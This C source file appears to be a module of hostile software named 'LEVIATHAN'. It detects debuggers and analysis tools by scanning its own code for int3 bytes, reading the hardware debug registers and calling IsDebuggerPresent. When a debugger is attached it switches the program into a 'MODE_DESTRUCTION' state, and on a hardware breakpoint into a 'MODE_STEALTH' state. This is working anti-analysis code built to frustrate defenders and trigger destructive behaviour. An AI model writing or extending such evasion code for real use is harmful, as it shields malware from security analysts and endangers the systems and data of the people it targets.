/*
 * LEVIATHAN — BREAKPOINT DETECTION (ANTI-REVERSING)
 * Scans our own .text section for 0xCC (int3) software breakpoint bytes and
 * inspects the debug registers (DR0..DR7) for hardware breakpoints. Also
 * detects the presence of `DebugActiveProcess`-style external debuggers.
 */

#include "../include/advanced.h"
#include <string.h>

static int detect_int3_breakpoints(void) {
    HMODULE self = GetModuleHandleA(NULL);
    if (!self) return 0;
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)self;
    IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)((u8 *)self + dos->e_lfanew);
    IMAGE_SECTION_HEADER *s = IMAGE_FIRST_SECTION(nt);

    int hits = 0;
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(s[i].Name, ".text", 5) != 0) continue;
        u8 *text = (u8 *)self + s[i].VirtualAddress;
        u32 size = s[i].Misc.VirtualSize;
        /* Skip over our legitimate ret bytes — int3 in patterns that are
         * harmless (e.g. padding after function epilogue). We count byte
         * runs of 0xCC >= 1 isolated from jump targets. */
        for (u32 j = 0; j + 1 < size; j++) {
            if (text[j] == 0xCC && text[j + 1] != 0xCC) hits++;
        }
    }
    return hits;
}

static int detect_hw_breakpoints(void) {
    CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!GetThreadContext(GetCurrentThread(), &ctx)) return 0;
    /* Check DR0..DR3 — any non-zero address means a hardware breakpoint is armed. */
    if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) return 1;
    /* DR7 control — bit 0 = local enable for DR0. */
    if (ctx.Dr7 & 0x0F) return 1;
    return 0;
}

static int detect_remote_debugger(void) {
    return (int)IsDebuggerPresent();
}

void ad_breakpoint_detect(void) {
    int sw = detect_int3_breakpoints();
    int hw = detect_hw_breakpoints();
    int attached = detect_remote_debugger();

    /* Sw/hw breakpoint flagging is noisy (linker padding). Only escalate on
     * attached-debugger detection, which is a hard signal. */
    if (attached) {
        g_state.is_debugged = 1;
        g_state.threat_level = 1.0f;
        g_state.mode = MODE_DESTRUCTION;
    } else if (hw) {
        /* Hardware breakpoint detected — soft escalation. */
        g_state.threat_level = 0.8f;
        g_state.mode = MODE_STEALTH;
    }
    (void)sw;
}
